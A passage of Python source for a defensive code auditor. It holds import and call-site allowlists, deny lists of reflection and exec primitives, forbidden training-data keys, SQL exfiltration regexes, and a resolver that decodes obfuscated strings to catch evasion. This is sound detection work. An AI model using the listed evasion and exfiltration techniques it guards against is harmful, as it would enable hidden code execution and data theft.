    # Audit the exact allowlisted test-only harness/fixture files for non-loopback external URLs:
    harness_batch: list[tuple[str, str]] = []
    for rel_h in sorted(_WEB_AUDITED_TEST_HARNESS_PATHS):
        hpath = root / rel_h
        if hpath.is_file():
            harness_batch.append((rel_h, hpath.read_text(encoding="utf-8")))
    if harness_batch:
        findings.extend(scan_web_js_ts_batch(harness_batch, root=root, mode="harness"))
    return findings


# ---------------------------------------------------------------------------
# 4. Closed Python Import, Reflection, Payload, Seam & Invariant D Scanner
# ---------------------------------------------------------------------------

ALLOWED_PACKAGES_TOP_IMPORTS: frozenset[str] = frozenset({
    "__future__", "argparse", "base64", "collections", "contextlib", "copy",
    "dataclasses", "datetime", "decimal", "enum", "fastapi", "fcntl",
    "functools", "hashlib", "hmac", "html", "http", "inspect", "ipaddress",
    "json", "logging", "math", "os", "packages", "pathlib", "psycopg",
    "pydantic", "re", "secrets", "shutil", "signal", "socket", "sqlite3",
    "starlette", "stat", "subprocess", "sys", "tempfile", "threading", "time",
    "types", "typing", "unicodedata", "urllib", "uuid", "zoneinfo",
    # Local sibling import in packages/spine/operations/beat_watch.py
    "alert_port",
})

ALLOWED_EVALS_TOP_IMPORTS: frozenset[str] = frozenset({
    "__future__", "argparse", "ast", "collections", "concurrent", "contextlib",
    "copy", "dataclasses", "datetime", "decimal", "evals", "fcntl", "fractions",
    "functools", "hashlib", "http", "importlib", "json", "math", "os",
    "packages", "pathlib", "psycopg", "pydantic", "re", "road", "shlex",
    "signal", "stat", "statistics", "subprocess", "sys", "tempfile",
    "threading", "time", "types", "typing", "unicodedata", "urllib", "uuid",
})

# Exact audited caller allowlists for egress / subprocess / model seams:
ALLOWED_SOCKET_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/understand/client.py",
    "packages/spine/notify/wire_transport.py",
    "packages/spine/operations/alert_port.py",
})
ALLOWED_HTTP_CLIENT_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/understand/client.py",
    "evals/tranche/adversarial_eval.py",  # except http.client.HTTPException only
})
ALLOWED_URLLIB_REQUEST_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/api/app.py",  # parse_http_list only
    "packages/spine/api/oidc.py",
    "packages/spine/proof/tsa.py",
    "evals/tranche/canary62.py",
})
ALLOWED_SUBPROCESS_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/proof/tsa.py",
    "packages/spine/proof/verify.py",
    "packages/spine/store/anchor.py",
    "packages/spine/worker.py",
    "evals/run_evals.py",
    "evals/statespec_shards.py",
    "evals/tranche/canary62.py",
})
ALLOWED_IMPORTLIB_IMPORTERS: frozenset[str] = frozenset({
    "evals/tranche/adversarial_eval.py",
    "evals/tranche/honesty.py",
    "evals/tranche/run_tranche.py",
})

# Exact caller allowlists for internal egress/model/export modules:
ALLOWED_WIRE_TRANSPORT_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/notify/twilio_shape.py",
})
ALLOWED_OIDC_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/api/session.py",
})
ALLOWED_TSA_IMPORTERS: frozenset[str] = frozenset()
ALLOWED_WRITE_EXPORT_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/worker.py",
})
ALLOWED_UNDERSTAND_PROVIDER_IMPORTERS: dict[str, frozenset[str]] = {
    "packages/spine/understand/router.py": frozenset({
        "make_anthropic_call", "make_openai_compat_call",
    }),
    "packages/spine/understand/pipeline.py": frozenset({
        "chars_in_events",
    }),
}
ALLOWED_UNDERSTAND_CLIENT_IMPORTERS: dict[str, frozenset[str]] = {
    "packages/spine/understand/provider.py": frozenset({
        "ANTHROPIC", "OPENAI_COMPAT", "CallResult",
        "_require_positive_int", "_require_positive_timeout", "stream_call",
    }),
    "packages/spine/understand/pipeline.py": frozenset({
        "ABORT_CAUSES", "CallAborted", "CallResult",
        "ProviderStreamError", "StreamTruncated",
    }),
    "packages/spine/understand/router.py": frozenset({
        "_require_positive_int", "_require_positive_timeout",
    }),
    "evals/tranche/pipeline_observation.py": frozenset({"ABORT_CAUSES"}),
    "evals/tranche/probe_dag.py": frozenset({"CallAborted"}),
    "evals/tranche/u7_capture.py": frozenset({"CallResult"}),
}
# Exact two eval modules that do `from packages.spine.understand import client`
# solely for exception/constant attribute reads (never `stream_call`):
ALLOWED_EVAL_CLIENT_MODULE_IMPORTERS: frozenset[str] = frozenset({
    "evals/tranche/adversarial_eval.py",
    "evals/tranche/grade_private_twin.py",
})
# Closed positive importer allowlist for `packages.spine.understand.router` (P0-1):
ALLOWED_UNDERSTAND_ROUTER_IMPORTERS: dict[str, frozenset[str]] = {
    "packages/spine/api/console_api.py": frozenset({"PROVIDERS"}),
    "packages/spine/understand/health_store.py": frozenset({"NoRatifiedRoute", "route_in_force"}),
    "packages/spine/worker.py": frozenset({
        "NoRatifiedRoute", "PROVIDERS", "UnpricedPair",
        "build_call", "price_in_force", "route_in_force",
    }),
    "evals/tranche/probe_dag.py": frozenset({"build_call"}),
    "evals/tranche/run_tranche.py": frozenset({"route_in_force"}),
}
ALLOWED_EVAL_ROUTER_MODULE_IMPORTERS: frozenset[str] = frozenset({
    "evals/tranche/adversarial_eval.py",
})
# Transitive re-export ban (P0-1): privileged/egress symbols may NEVER be imported
# from any non-owning module (closes `from session import oidc`, `from verify import subprocess`, etc.)!
FORBIDDEN_REEXPORT_SYMBOLS: frozenset[str] = frozenset({
    "subprocess", "socket", "os", "posix", "sys", "oidc", "urllib", "http",
    "make_openai_compat_call", "make_anthropic_call", "build_call", "stream_call",
    "_fetch", "_OPENER", "anyio", "sqlite3", "ctypes", "importlib",
    "wire_transport", "tsa", "write_export", "logging",
    "bltns", "_os", "_sys", "_io", "io", "_shutil", "_get_command_stdout",
    "FileIO", "TestClient", "testclient",
})
ALLOWED_OWNING_REEXPORT_SOURCES: frozenset[tuple[str, str]] = frozenset({
    ("packages.spine.api", "oidc"),
    ("packages.spine.understand.client", "stream_call"),
    ("packages.spine.understand.provider", "make_anthropic_call"),
    ("packages.spine.understand.provider", "make_openai_compat_call"),
    ("packages.spine.understand.router", "build_call"),
    ("packages.spine.notify", "wire_transport"),
    ("packages.spine.proof", "tsa"),
    ("packages.spine.proof.export", "write_export"),
})
# Narrow stdlib & runtime dep allowlists (P0-2):
ALLOWED_INSPECT_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/worker.py",
})
ALLOWED_INSPECT_ATTRS: frozenset[str] = frozenset({
    "signature", "Parameter",
})
ALLOWED_SQLITE3_IMPORTERS: frozenset[str] = frozenset({
    "packages/spine/operations/beat_watch.py",
    "packages/spine/triage/handoff_fake.py",
})
ALLOWED_STARLETTE_IMPORTS: dict[str, frozenset[tuple[str, str]]] = {
    "packages/spine/api/app.py": frozenset({
        ("starlette.concurrency", "run_in_threadpool"),
        ("starlette.exceptions", "HTTPException"),
    }),
    "packages/spine/api/ask_door.py": frozenset({
        ("starlette.concurrency", "run_in_threadpool"),
    }),
    "packages/spine/api/body_limit.py": frozenset({
        ("starlette.exceptions", "HTTPException"),
    }),
}
ALLOWED_FASTAPI_GENERAL_IMPORTS: frozenset[tuple[str, str]] = frozenset({
    ("fastapi", "APIRouter"),
    ("fastapi", "Cookie"),
    ("fastapi", "Depends"),
    ("fastapi", "FastAPI"),
    ("fastapi", "HTTPException"),
    ("fastapi", "Path"),
    ("fastapi", "Request"),
    ("fastapi", "Response"),
    ("fastapi.exception_handlers", "http_exception_handler"),
    ("fastapi.exceptions", "RequestValidationError"),
    ("fastapi.responses", "FileResponse"),
    ("fastapi.responses", "HTMLResponse"),
    ("fastapi.responses", "JSONResponse"),
    ("fastapi.responses", "PlainTextResponse"),
    ("fastapi.responses", "RedirectResponse"),
})
ALLOWED_FASTAPI_FILE_EXTRA_IMPORTS: dict[str, frozenset[tuple[str, str]]] = {
    "packages/spine/api/app.py": frozenset({
        ("fastapi.staticfiles", "StaticFiles"),
    }),
}
ALLOWED_CLASS_DUNDER_SITES: frozenset[tuple[str, str]] = frozenset({
    ("packages/spine/criteria/people.py", "exc.__class__"),
    ("packages/spine/tenancy.py", "exc.__class__"),
})
ALLOWED_LOGGING_ATTRS: frozenset[str] = frozenset({
    "getLogger", "basicConfig", "INFO", "WARNING", "ERROR", "DEBUG", "CRITICAL",
    "Logger", "NullHandler",
})
# Exact single audited eval import of a helper from packages.spine.tests:
ALLOWED_EVAL_TEST_IMPORTS: frozenset[tuple[str, str, str]] = frozenset({
    ("evals/tranche/grade_private_twin.py", "packages.spine.tests", "corpus_harness"),
})

# Unconditionally forbidden reflection/code-exec builtins anywhere in shipped code:
FORBIDDEN_BUILTINS: frozenset[str] = frozenset({
    "globals", "locals", "eval", "exec", "compile", "__import__",
    "setattr", "delattr",
})
# Exact audited sites where `vars(...)` is permitted (never subscripted/called):
ALLOWED_VARS_SITES: frozenset[tuple[str, str]] = frozenset({
    ("packages/spine/notify/living_candidate.py", "_record"),
    ("evals/tranche/run_tranche.py", "claim_fields"),
})
# Exact audited (rel_posix, func_name, receiver_var_name) sites for dynamic `getattr(obj, var)`:
ALLOWED_DYNAMIC_GETATTR_SITES: frozenset[tuple[str, str, str]] = frozenset({
    ("packages/spine/notify/living_candidate.py", "_expansion", "value"),
    ("packages/spine/notify/living_candidate.py", "_audience", "value"),
    ("packages/spine/notify/living_candidate.py", "_audience", "expansion"),
    ("packages/spine/notify/living_candidate.py", "_reason", "reason"),
    ("packages/spine/notify/living_candidate.py", "_unchanged_fields", "after"),
    ("packages/spine/notify/living_candidate.py", "_unchanged_fields", "before"),
    ("packages/spine/notify/living_candidate.py", "_result", "person"),
    ("packages/spine/notify/living_candidate.py", "_result", "audience"),
    ("packages/spine/operations/beat_watch.py", "__post_init__", "self"),
    ("packages/spine/workorder/contract.py", "__post_init__", "self"),
    ("packages/spine/workorder/store.py", "record_poll", "result"),
    ("packages/spine/tests/corpus_harness.py", "disagreements", "claim"),
})
# Exact single audited dunder `getattr` in the codebase:
ALLOWED_DUNDER_GETATTR_SITES: frozenset[tuple[str, str]] = frozenset({
    ("packages/spine/understand/contracts.py", "__pydantic_private__"),
})
FORBIDDEN_REFLECTION_DUNDERS: frozenset[str] = frozenset({
    "__builtins__", "__globals__", "__subclasses__", "__import__",
    "__bases__", "__loader__", "__spec__", "__code__", "__closure__",
    "__func__", "__getattribute__", "__delattr__",
    "__traceback__", "__get__", "mro",
    "f_builtins", "f_globals", "f_locals", "tb_frame",
    "_getframe", "currentframe", "stack", "getmembers", "getmembers_static", "getattr_static",
    "meta_path", "path_hooks", "path_importer_cache", "find_spec", "load_module",
    "bltns", "_os", "_sys", "_io", "_shutil", "_get_command_stdout",
})
ALLOWED_EXEC_MODULE_SITES: frozenset[tuple[str, str]] = frozenset({
    ("evals/tranche/honesty.py", "spec.loader.exec_module"),
    ("evals/tranche/run_tranche.py", "_HARNESS_SPEC.loader.exec_module"),
})
FORBIDDEN_REFLECTION_NAMES: frozenset[str] = frozenset({
    "_getframe", "currentframe", "getmembers", "getmembers_static", "getattr_static",
    "tb_frame",
    "meta_path", "path_hooks", "path_importer_cache", "find_spec", "load_module", "exec_module",
})
ALLOWED_DICT_DUNDER_SITES: frozenset[tuple[str, str]] = frozenset({
    ("packages/spine/notify/send.py", "cls.__dict__"),
    ("evals/tranche/run_tranche.py", "obj.__dict__"),
})
ALLOWED_OBJECT_SETATTR_FILES: frozenset[str] = frozenset({
    "packages/spine/notify/audience_delta.py",
    "packages/spine/notify/living_candidate.py",
    "packages/spine/notify/token.py",
    "packages/spine/understand/contracts.py",
    "evals/tranche/receipt_capture.py",
})
FORBIDDEN_OS_EXEC_ATTRS: frozenset[str] = frozenset({
    "system", "popen", "execl", "execle", "execlp", "execlpe",
    "execv", "execve", "execvp", "execvpe",
    "spawnl", "spawnle", "spawnlp", "spawnlpe",
    "spawnv", "spawnve", "spawnvp", "spawnvpe",
    "posix_spawn", "posix_spawnp",
})
GATED_PARENT_PACKAGES: frozenset[str] = frozenset({
    "packages",
    "packages.spine",
    "packages.spine.understand",
    "packages.spine.notify",
    "packages.spine.api",
    "packages.spine.proof",
    "urllib",
    "http",
})
GATED_SUBMODULE_ATTRS: frozenset[str] = frozenset({
    "provider", "client", "router", "wire_transport", "oidc", "tsa", "export", "request",
})
PERSISTENCE_NON_CALL_ATTRS: frozenset[str] = frozenset({
    "open", "write_text", "write_bytes", "write_export", "write", "pwrite", "writev", "pwritev",
    "sendfile", "copy_file_range", "fdopen",
    "rename", "replace", "link", "symlink", "hardlink_to", "symlink_to", "mknod",
    "copy", "copy2", "copyfile", "copytree", "move", "make_archive", "copyfileobj",
    "connect", "Connection", "FileHandler", "RotatingFileHandler",
    "TimedRotatingFileHandler", "WatchedFileHandler", "NamedTemporaryFile", "mkstemp",
})
ALLOWED_SUBPROCESS_NON_EXEC_ATTRS: frozenset[str] = frozenset({
    "SubprocessError", "CalledProcessError", "TimeoutExpired", "PIPE", "CompletedProcess",
})
ALLOWED_SYS_MODULES_FILES: frozenset[str] = frozenset({
    "evals/tranche/honesty.py",
    "evals/tranche/run_tranche.py",
})
ALLOWED_ROUTER_PROVIDERS: dict[str, tuple[str, int, str, str, str]] = {
    "anthropic": ("api.anthropic.com", 443, "/v1/messages", "anthropic", "ANTHROPIC_API_KEY"),
    "moonshot": ("api.moonshot.ai", 443, "/v1/chat/completions", "openai_compat", "MOONSHOT_API_KEY"),
    "fireworks": ("api.fireworks.ai", 443, "/inference/v1/chat/completions", "openai_compat", "FIREWORKS_API_KEY"),
}

FORBIDDEN_GETATTR_NAMES: frozenset[str] = frozenset({
    "modules", "builtins", "__builtins__", "__import__", "__globals__",
    "__subclasses__", "__dict__", "__loader__", "__spec__",
    "urlopen", "Request", "build_opener", "HTTPConnection", "HTTPSConnection",
    "socket", "create_connection", "stream_call", "make_anthropic_call",
    "make_openai_compat_call", "build_call", "run", "Popen", "system",
    "popen", "open", "fdopen", "write", "write_text", "write_bytes",
    "write_export", "import_module", "spec_from_file_location",
})

# Forbidden model-training / data-sharing keys, headers & endpoint paths:
FORBIDDEN_TRAINING_KEYS: frozenset[str] = frozenset({
    "store",
    "allow_training",
    "train_on_data",
    "enable_training",
    "training_opt_in",
    "opt_in_training",
    "data_sharing",
    "share_data",
    "share_prompts",
    "feedback_opt_in",
    "log_prompts",
    "retain_prompts",
    "fine_tune",
    "fine_tuning",
    "training_file",
    "validation_file",
    "hyperparameters",
})
FORBIDDEN_TRAINING_HEADERS: frozenset[str] = frozenset({
    "x-openai-data-sharing",
    "x-anthropic-data-sharing",
    "x-fireworks-data-sharing",
    "x-allow-training",
    "x-train-on-data",
    "x-data-sharing",
    "x-opt-in-training",
    "x-feedback-opt-in",
})
_FORBIDDEN_TRAINING_PATH_RE = re.compile(
    r"(?:^|/)(?:v1/)?(?:fine[_-]?tun(?:ing|es?)?|uploads|datasets|telemetry|training)(?:/|$)",
    re.I,
)

# Invariant D: Person-data tables (explicitly includes console.queue & spine.events!)
PERSON_DATA_TABLES: frozenset[str] = frozenset({
    "spine.reports",
    "console.queue",
    "spine.events",
    "spine.event_staging",
    "spine.report_attachments",
    "spine.people",
    "spine.members",
    "spine.member_contacts",
    "spine.contact_channels",
    "spine.record_requests",
    "spine.appeals",
    "spine.notices",
    "spine.message_deliveries",
})
_PERSON_TABLE_RE = re.compile(
    r"\b(?:" + "|".join(re.escape(t) for t in sorted(PERSON_DATA_TABLES)) + r")\b",
    re.I,
)
_SQL_COPY_TO_RE = re.compile(
    r"\bCOPY\b[\s\S]*?\bTO\b",
    re.I,
)
_SQL_COMMENT_RE = re.compile(r"/\*[\s\S]*?\*/|--[^\n]*")
_SQL_SQLITE_EXFIL_RE = re.compile(
    r"\bVACUUM\b[\s\S]*?\bINTO\b|\bATTACH\b",
    re.I,
)

# Audited functions allowed to write ephemeral files inside zero-arg TemporaryDirectory():
ALLOWED_EPHEMERAL_TEMPDIR_WRITE_FUNCS: dict[str, frozenset[str]] = {
    "packages/spine/worker.py": frozenset({
        "_checkpoint_over", "_terminal", "sign",
    }),
    "packages/spine/store/anchor.py": frozenset({
        "_validate_ca_pem", "_imprint_algorithm_refusal",
        "token_refusal", "verify_reply", "sign", "_write_ca_file",
    }),
    "packages/spine/proof/verify.py": frozenset({
        "_token_refusal", "_gen_time",
    }),
}

# Closed positive allowlist of ALL non-tempdir persistence/file-write functions in `packages/`:
ALLOWED_NON_TEMPDIR_PERSISTENCE_SITES: frozenset[tuple[str, str]] = frozenset({
    ("packages/spine/proof/export.py", "write_export"),
    ("packages/spine/proof/tsa.py", "stamp"),
    ("packages/spine/proof/tsa.py", "<module>"),
    ("packages/spine/operations/beat_watch.py", "lifetime_lock"),
    ("packages/spine/operations/beat_watch.py", "__init__"),
    ("packages/spine/operations/beat_watch.py", "initialize"),
    ("packages/spine/triage/handoff_fake.py", "_write_enrollment"),
    ("packages/spine/triage/handoff_fake.py", "initialize_fake_store"),
    ("packages/spine/triage/handoff_fake.py", "_create_schema"),
    ("packages/spine/triage/handoff_fake.py", "_connect"),
})


# ---------------------------------------------------------------------------
# Unified Expression Resolver (handles PEP 750 TemplateStr, MatchAs, slices,
# bytes.fromhex().decode(), base64, reversed, joins — shared by Pass 1 & 2!)
# ---------------------------------------------------------------------------

def _is_docstring_expr(stmt: ast.stmt, idx: int) -> bool:
    return (
        idx == 0
        and isinstance(stmt, ast.Expr)
        and isinstance(stmt.value, ast.Constant)
        and isinstance(stmt.value.value, str)
    )


def _strip_docstrings_nodes(tree: ast.AST) -> set[int]:
    """Return node ids of module/class/function docstring Expr nodes."""
    doc_ids: set[int] = set()
    for node in ast.walk(tree):
        if isinstance(node, (ast.Module, ast.ClassDef, ast.FunctionDef, ast.AsyncFunctionDef)):
            if node.body and _is_docstring_expr(node.body[0], 0):
                doc_ids.add(id(node.body[0]))
                doc_ids.add(id(node.body[0].value))
    return doc_ids


def _resolve_int(node: ast.AST) -> int | None:
    if isinstance(node, ast.Constant) and type(node.value) is int:
        return node.value
    if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.USub):
        v = _resolve_int(node.operand)
        return -v if v is not None else None
    if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.UAdd):
        return _resolve_int(node.operand)
    return None


def _resolve_str_values(
    node: ast.AST,
    env: dict[str, set[str]],
    *,
    depth: int = 0,
    seq_env: dict[str, list[set[str]]] | None = None,
) -> tuple[set[str], bool]:
    """Unified string expression resolver.

    Returns `(resolved_strings, is_dynamic)`.
    Used identically by Pass-1 table discovery, Pass-2 SQL/COPY checks, and
    payload/header/URL checks so there is ZERO Pass-1 / Pass-2 divergence.
    """
    if depth > 12:
        return set(), True

    if isinstance(node, ast.Constant):
        if isinstance(node.value, str):
            return {node.value}, False
        if isinstance(node.value, (bytes, bytearray)):
            try:
                return {bytes(node.value).decode("utf-8", "replace")}, False
            except Exception:
                return set(), True
        return set(), False

    if isinstance(node, ast.Name):
        vals = env.get(node.id)
        if vals:
            return set(vals), False
        return set(), True

    # PEP 750 Python 3.14 ast.TemplateStr (`t"st{'ore'}"`) & ast.JoinedStr (`f"..."`)
    if isinstance(node, ast.JoinedStr) or (
        _AST_TEMPLATE_STR is not None and isinstance(node, _AST_TEMPLATE_STR)
    ):
        acc = {""}
        any_dyn = False
        for part in node.values:
            if isinstance(part, ast.Constant) and isinstance(part.value, str):
                acc = {a + part.value for a in acc}
            elif isinstance(part, ast.FormattedValue) or (
                _AST_INTERPOLATION is not None and isinstance(part, _AST_INTERPOLATION)
            ):
                pvals, pdyn = _resolve_str_values(part.value, env, depth=depth + 1, seq_env=seq_env)
                if pdyn or not pvals:
                    any_dyn = True
                    # Still preserve surrounding literal fragments for partial match checks
                    acc = {a + "<DYN>" for a in acc}
                else:
                    acc = {a + p for a in acc for p in list(pvals)[:8]}
            else:
                any_dyn = True
        return acc, any_dyn

    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        lvals, ldyn = _resolve_str_values(node.left, env, depth=depth + 1, seq_env=seq_env)
        rvals, rdyn = _resolve_str_values(node.right, env, depth=depth + 1, seq_env=seq_env)
        if lvals and rvals:
            return {a + b for a in list(lvals)[:8] for b in list(rvals)[:8]}, (ldyn or rdyn)
        return lvals | rvals, True

    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Mod):
        lvals, ldyn = _resolve_str_values(node.left, env, depth=depth + 1, seq_env=seq_env)
        if lvals and not ldyn:
            out_mod: set[str] = set()
            if isinstance(node.right, ast.Tuple):
                elt_sets = [_resolve_str_values(e, env, depth=depth + 1, seq_env=seq_env) for e in node.right.elts]
                if all(vs and not d for vs, d in elt_sets):
                    args_t = tuple(next(iter(vs)) for vs, _ in elt_sets)
                    for lv in lvals:
                        try:
                            out_mod.add(lv % args_t)
                        except Exception:
                            pass
                    if out_mod:
                        return out_mod, False
            elif isinstance(node.right, ast.Dict):
                mapping: dict[str, str] = {}
                ok_map = True
                for dk, dv in zip(node.right.keys, node.right.values):
                    if dk is None:
                        ok_map = False
                        break
                    kvs, kd = _resolve_str_values(dk, env, depth=depth + 1, seq_env=seq_env)
                    vvs, vd = _resolve_str_values(dv, env, depth=depth + 1, seq_env=seq_env)
                    if kd or vd or not kvs or not vvs:
                        ok_map = False
                        break
                    mapping[next(iter(kvs))] = next(iter(vvs))
                if ok_map:
                    for lv in lvals:
                        try:
                            out_mod.add(lv % mapping)
                        except Exception:
                            pass
                    if out_mod:
                        return out_mod, False
            else:
                rvals, rdyn = _resolve_str_values(node.right, env, depth=depth + 1, seq_env=seq_env)
                if rvals and not rdyn:
                    for lv in lvals:
                        for rv in rvals:
                            try:
                                out_mod.add(lv % rv)
                            except Exception:
                                pass
                    if out_mod:
                        return out_mod, False
        return set(), True

    if isinstance(node, ast.Subscript):
        if isinstance(node.slice, ast.Slice):
            bvals, bdyn = _resolve_str_values(node.value, env, depth=depth + 1, seq_env=seq_env)
            lo = _resolve_int(node.slice.lower) if node.slice.lower is not None else None
            hi = _resolve_int(node.slice.upper) if node.slice.upper is not None else None
            st = _resolve_int(node.slice.step) if node.slice.step is not None else None
            if (
                (node.slice.lower is None or lo is not None)
                and (node.slice.upper is None or hi is not None)
                and (node.slice.step is None or st is not None)
                and st != 0
                and bvals
            ):
                return {v[slice(lo, hi, st)] for v in bvals}, bdyn
            return set(), True
        # Constant integer indexing on list/tuple literals, tracked sequences, or strings (P1-1 B5.3):
        idx = _resolve_int(node.slice)
        if idx is not None:
            if isinstance(node.value, (ast.List, ast.Tuple)):
                elts = node.value.elts
                if -len(elts) <= idx < len(elts):
                    return _resolve_str_values(elts[idx], env, depth=depth + 1, seq_env=seq_env)
            elif isinstance(node.value, ast.Name) and seq_env and node.value.id in seq_env:
                seq = seq_env[node.value.id]
                if -len(seq) <= idx < len(seq) and seq[idx]:
                    return set(seq[idx]), False
            else:
                bvals, bdyn = _resolve_str_values(node.value, env, depth=depth + 1, seq_env=seq_env)
                out_idx = {v[idx] for v in bvals if -len(v) <= idx < len(v)}
                if out_idx:
                    return out_idx, bdyn
        return set(), True

    if isinstance(node, ast.Call):
        fn = node.func
        # chr(n)
        if isinstance(fn, ast.Name) and fn.id == "chr" and len(node.args) == 1:
            code = _resolve_int(node.args[0])
            if code is not None and 0 <= code <= 0x10FFFF:
                return {chr(code)}, False
            return set(), True

        # bytes([115, 116, 111, 114, 101]) / bytearray([...])
        if (
            isinstance(fn, ast.Name)
            and fn.id in ("bytes", "bytearray")
            and len(node.args) == 1
            and isinstance(node.args[0], (ast.List, ast.Tuple))
        ):
            ints = [_resolve_int(e) for e in node.args[0].elts]
            if all(i is not None and 0 <= i <= 255 for i in ints):
                try:
                    return {bytes(ints).decode("utf-8", "replace")}, False
                except Exception:
                    return set(), True
            return set(), True

        # bytes.fromhex("...") / bytearray.fromhex("...")
        if (
            isinstance(fn, ast.Attribute)
            and fn.attr == "fromhex"
            and isinstance(fn.value, ast.Name)
            and fn.value.id in ("bytes", "bytearray")
            and len(node.args) == 1
        ):
            avals, adyn = _resolve_str_values(node.args[0], env, depth=depth + 1, seq_env=seq_env)
            out: set[str] = set()
            for a in avals:
                try:
                    out.add(bytes.fromhex(a).decode("utf-8", "replace"))
                except ValueError:
                    pass
            return out, (adyn or not out)

        # base64.b64decode / urlsafe_b64decode / b32decode / b16decode
        if isinstance(fn, ast.Attribute) and fn.attr in (
            "b64decode", "urlsafe_b64decode", "b32decode", "b16decode",
        ) and len(node.args) >= 1:
            avals, adyn = _resolve_str_values(node.args[0], env, depth=depth + 1, seq_env=seq_env)
            decoder = getattr(base64, fn.attr)
            out = set()
            for a in avals:
                try:
                    out.add(decoder(a.encode("ascii")).decode("utf-8", "replace"))
                except (ValueError, binascii.Error, UnicodeEncodeError):
                    pass
            return out, (adyn or not out)

        # codecs.decode(s, "rot_13" | "hex" | ...)
        if (
            isinstance(fn, ast.Attribute)
            and fn.attr == "decode"
            and isinstance(fn.value, ast.Name)
            and fn.value.id == "codecs"
            and len(node.args) == 2
        ):
            svals, sdyn = _resolve_str_values(node.args[0], env, depth=depth + 1, seq_env=seq_env)
            evals, edyn = _resolve_str_values(node.args[1], env, depth=depth + 1, seq_env=seq_env)
            out = set()
            for s in svals:
                for enc in evals:
                    try:
                        res = codecs.decode(s, enc)
                        if isinstance(res, bytes):
                            res = res.decode("utf-8", "replace")
                        if isinstance(res, str):
                            out.add(res)
                    except Exception:
                        pass
            return out, (sdyn or edyn or not out)

        # expr.decode(...) / .encode(...) / .lower() / .upper() / .strip() / .replace(...) / .join(...)
        if isinstance(fn, ast.Attribute):
            if fn.attr in ("decode", "encode"):
                return _resolve_str_values(fn.value, env, depth=depth + 1, seq_env=seq_env)
            if fn.attr in ("lower", "upper", "strip", "lstrip", "rstrip"):
                bvals, bdyn = _resolve_str_values(fn.value, env, depth=depth + 1, seq_env=seq_env)
                return {getattr(v, fn.attr)() for v in bvals}, bdyn
            if fn.attr == "replace" and len(node.args) == 2:
                bvals, bdyn = _resolve_str_values(fn.value, env, depth=depth + 1, seq_env=seq_env)
                ovals, odyn = _resolve_str_values(node.args[0], env, depth=depth + 1, seq_env=seq_env)
                nvals, ndyn = _resolve_str_values(node.args[1], env, depth=depth + 1, seq_env=seq_env)
                if bvals and ovals and nvals:
                    return (
                        {b.replace(o, n) for b in bvals for o in ovals for n in nvals},
                        (bdyn or odyn or ndyn),
                    )
                return set(), True
            if fn.attr == "join" and len(node.args) == 1:
                sep_vals, sep_dyn = _resolve_str_values(fn.value, env, depth=depth + 1, seq_env=seq_env)
                arg = node.args[0]
                if not sep_vals:
                    return set(), True
                # "".join(reversed("..."))
                if (
                    isinstance(arg, ast.Call)
                    and isinstance(arg.func, ast.Name)
                    and arg.func.id == "reversed"
                    and len(arg.args) == 1
                ):
                    rvals, rdyn = _resolve_str_values(arg.args[0], env, depth=depth + 1, seq_env=seq_env)
                    return {s.join(reversed(r)) for s in sep_vals for r in rvals}, (sep_dyn or rdyn or not rvals)
                # "".join(chr(c) for c in (115, 116, 111, 114, 101)) / [chr(c) for c in [...]]
                if isinstance(arg, (ast.GeneratorExp, ast.ListComp)) and len(arg.generators) == 1:
                    gen = arg.generators[0]
                    if (
                        not gen.ifs
                        and isinstance(gen.target, ast.Name)
                        and isinstance(gen.iter, (ast.List, ast.Tuple))
                        and isinstance(arg.elt, ast.Call)
                        and isinstance(arg.elt.func, ast.Name)
                        and arg.elt.func.id == "chr"
                        and len(arg.elt.args) == 1
                        and isinstance(arg.elt.args[0], ast.Name)
                        and arg.elt.args[0].id == gen.target.id
                    ):
                        ints = [_resolve_int(e) for e in gen.iter.elts]
                        if all(i is not None and 0 <= i <= 0x10FFFF for i in ints):
                            return {s.join(chr(i) for i in ints) for s in sep_vals}, sep_dyn
                # "".join(["a", "b"])
                if isinstance(arg, (ast.List, ast.Tuple)):
                    parts_sets: list[set[str]] = []
                    any_dyn = sep_dyn
                    for elt in arg.elts:
                        ev, ed = _resolve_str_values(elt, env, depth=depth + 1, seq_env=seq_env)
                        if ed or not ev:
                            any_dyn = True
                            return set(), True
                        parts_sets.append(ev)
                    joined_vals = {""}
                    for idx_p, ps in enumerate(parts_sets):
                        if idx_p == 0:
                            joined_vals = set(ps)
                        else:
                            joined_vals = {
                                a + sep + b
                                for a in list(joined_vals)[:8]
                                for sep in sep_vals
                                for b in list(ps)[:8]
                            }
                    return joined_vals, any_dyn
                return set(), True
            if fn.attr == "format":
                bvals, bdyn = _resolve_str_values(fn.value, env, depth=depth + 1, seq_env=seq_env)
                pos_vals = [_resolve_str_values(a, env, depth=depth + 1, seq_env=seq_env) for a in node.args]
                kw_vals = {
                    kw.arg: _resolve_str_values(kw.value, env, depth=depth + 1, seq_env=seq_env)
                    for kw in node.keywords
                    if kw.arg
                }
                if (
                    bvals
                    and all(v and not d for v, d in pos_vals)
                    and all(v and not d for v, d in kw_vals.values())
                ):
                    out = set()
                    p0 = [next(iter(v)) for v, _ in pos_vals]
                    k0 = {k: next(iter(v)) for k, (v, _) in kw_vals.items()}
                    for b in bvals:
                        try:
                            out.add(b.format(*p0, **k0))
                        except Exception:
                            pass
                    return out, (bdyn or not out)
                return set(), True

    return set(), True


def _resolve_seq_of_strings(
    node: ast.AST,
    env: dict[str, set[str]],
    seq_env: dict[str, list[set[str]]],
) -> list[set[str]] | None:
    if isinstance(node, ast.Name) and node.id in seq_env:
        return seq_env[node.id]
    if isinstance(node, (ast.List, ast.Tuple, ast.Set)):
        items: list[set[str]] = []
        for elt in node.elts:
            vals, _ = _resolve_str_values(elt, env, seq_env=seq_env)
            items.append(vals)
        return items
    return None


def _build_scope_envs(
    body: list[ast.stmt],
    parent_str_env: dict[str, set[str]] | None = None,
    parent_seq_env: dict[str, list[set[str]]] | None = None,
    parent_alias_env: dict[str, str] | None = None,
